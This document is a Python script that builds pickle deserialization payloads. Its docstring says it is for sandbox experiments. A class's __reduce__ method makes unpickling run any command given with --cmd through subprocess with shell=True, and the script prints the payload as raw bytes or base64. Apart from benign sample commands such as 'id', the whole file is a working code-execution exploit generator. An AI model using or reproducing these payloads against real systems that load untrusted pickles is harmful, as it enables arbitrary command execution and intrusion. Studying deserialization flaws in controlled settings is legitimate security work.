"""Offline Python pickle payload generator for sandbox experiments.

Usage:
  pickle-payload --cmd "id" --protocol 4 > payload.pkl
  pickle-payload --b64 --cmd "echo marker"
"""

from __future__ import annotations

import argparse
import base64
import pickle
import sys


class _CommandExec:
    def __init__(self, command: str) -> None:
        self.command = command

    def __reduce__(self):
        return (self._runner, (self.command,))

    @staticmethod
    def _runner(command: str):
        import subprocess

        return subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)


def main() -> int:
    parser = argparse.ArgumentParser(description="Generate Python pickle payload offline")
    parser.add_argument("--cmd", required=True, help="Command string to embed")
    parser.add_argument("--protocol", type=int, default=4, choices=range(0, 6))
    parser.add_argument("--b64", action="store_true", help="Print base64 instead of raw bytes")
    args = parser.parse_args()
    payload = pickle.dumps(_CommandExec(args.cmd), protocol=args.protocol)
    if args.b64:
        sys.stdout.write(base64.b64encode(payload).decode("ascii") + "\n")
    else:
        sys.stdout.buffer.write(payload)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
